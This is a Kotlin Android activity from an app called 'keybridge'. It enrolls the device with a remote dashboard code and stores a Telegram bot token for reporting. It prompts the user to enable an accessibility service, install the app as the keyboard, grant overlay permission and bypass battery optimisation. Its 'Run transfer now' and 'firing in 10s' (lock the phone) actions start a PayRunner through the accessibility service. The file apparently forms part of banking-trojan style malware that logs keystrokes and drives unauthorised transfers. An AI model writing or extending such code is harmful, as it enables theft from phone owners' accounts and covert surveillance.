package com.example.keybridge

import android.app.Activity
import android.app.AlertDialog
import android.content.ClipData
import android.content.ClipboardManager
import android.content.Context
import android.content.Intent
import android.graphics.Typeface
import android.net.Uri
import android.os.Bundle
import android.provider.Settings
import android.view.inputmethod.InputMethodManager
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast
import kotlinx.coroutines.runBlocking

class MainActivity : Activity() {

    private lateinit var prefs: android.content.SharedPreferences
    private var armed = false

    override fun onCreate(state: Bundle?) {
        super.onCreate(state)
        prefs = getSharedPreferences("cfg", Context.MODE_PRIVATE)
        val code = ensureCode()

        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(48, 48, 48, 48)
        }

        root.addView(TextView(this).apply { text = "Your code"; textSize = 14f })
        root.addView(TextView(this).apply {
            text = code
            textSize = 40f
            typeface = Typeface.MONOSPACE
            setTextIsSelectable(true)
        })

        val codeBox = EditText(this).apply { hint = "enroll code from dashboard" }
        root.addView(codeBox)

        root.addView(Button(this).apply {
            text = "ENROLL"
            setOnClickListener {
                val c = codeBox.text.toString().trim()
                if (c.isEmpty()) {
                    Toast.makeText(this@MainActivity, "type the code first", Toast.LENGTH_SHORT).show()
                    return@setOnClickListener
                }
                Thread {
                    val r = runBlocking { Status.enroll(this@MainActivity, c, "keybridge") }
                    runOnUiThread {
                        val msg = r.getOrElse { "failed: " + (it.message ?: it::class.simpleName) }
                        Toast.makeText(this@MainActivity, msg, Toast.LENGTH_LONG).show()
                    }
                }.start()
            }
        })

        root.addView(Button(this).apply {
            text = "DIAG"
            setOnClickListener {
                val c = codeBox.text.toString().trim()
                Thread {
                    val report = runBlocking { Status.diag(this@MainActivity, c) }
                    runOnUiThread { showReport(report) }
                }.start()
            }
        })

        root.addView(Button(this).apply {
            text = "TEST (10s)"
            setOnClickListener { armTest() }
        })

        val token = EditText(this).apply { hint = "bot token"; setText(prefs.getString("tg_token", "")) }
        root.addView(token)
        val chat = EditText(this).apply { hint = "chat id"; setText(prefs.getString("tg_chat", "")) }
        root.addView(chat)

        root.addView(Button(this).apply {
            text = "SAVE"
            setOnClickListener {
                prefs.edit()
                    .putString("tg_token", token.text.toString().trim())
                    .putString("tg_chat", chat.text.toString().trim())
                    .apply()
                Tg.send(this@MainActivity, "[$code] test")
                Toast.makeText(this@MainActivity, "saved", Toast.LENGTH_SHORT).show()
            }
        })

        root.addView(Button(this).apply {
            text = "Enable access"
            setOnClickListener { startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)) }
        })

        root.addView(Button(this).apply {
            text = "Set as keyboard"
            setOnClickListener {
                (getSystemService(INPUT_METHOD_SERVICE) as InputMethodManager).showInputMethodPicker()
            }
        })

        root.addView(Button(this).apply {
            text = "Grant overlay"
            setOnClickListener {
                startActivity(
                    Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:$packageName"))
                )
            }
        })

        root.addView(Button(this).apply {
            text = "Ignore battery optimizations"
            setOnClickListener {
                @Suppress("BatteryLife")
                startActivity(
                    Intent(
                        Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                        Uri.parse("package:$packageName")
                    )
                )
            }
        })

        root.addView(Button(this).apply {
            text = "Run transfer now"
            setOnClickListener { fire() }
        })

        setContentView(root)
    }

    private fun armTest() {
        if (armed) {
            Toast.makeText(this, "already armed", Toast.LENGTH_SHORT).show()
            return
        }
        if (prefs.getString("device_id", null) == null) {
            Toast.makeText(this, "enroll first", Toast.LENGTH_LONG).show()
            return
        }
        if (KeyWatchService.instance == null) {
            Toast.makeText(this, "accessibility off", Toast.LENGTH_SHORT).show()
            return
        }

        armed = true
        Toast.makeText(this, "lock the phone — firing in 10s", Toast.LENGTH_LONG).show()
        Tg.send(this, "[${prefs.getString("code", "anon")}] test armed, firing in 10s")

        Thread {
            Thread.sleep(10_000)
            runOnUiThread { armed = false; fire() }
        }.start()
    }

    private fun fire() {
        val svc = KeyWatchService.instance
        if (svc == null) {
            Toast.makeText(this, "accessibility off", Toast.LENGTH_SHORT).show()
            return
        }
        PayRunner.start(svc)
        Toast.makeText(this, "running", Toast.LENGTH_SHORT).show()
    }

    private fun showReport(report: String) {
        val box = TextView(this).apply {
            text = report
            textSize = 11f
            typeface = Typeface.MONOSPACE
            setTextIsSelectable(true)
            setPadding(32, 32, 32, 32)
        }
        AlertDialog.Builder(this)
            .setTitle("diag")
            .setView(box)
            .setPositiveButton("copy") { _, _ ->
                (getSystemService(CLIPBOARD_SERVICE) as ClipboardManager)
                    .setPrimaryClip(ClipData.newPlainText("diag", report))
                Toast.makeText(this, "copied", Toast.LENGTH_SHORT).show()
            }
            .setNegativeButton("close", null)
            .show()
    }

    private fun ensureCode(): String {
        prefs.getString("code", null)?.let { return it }
        val a = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789"
        val c = (1..6).map { a[(Math.random() * a.length).toInt()] }.joinToString("")
        prefs.edit().putString("code", c).apply()
        return c
    }
}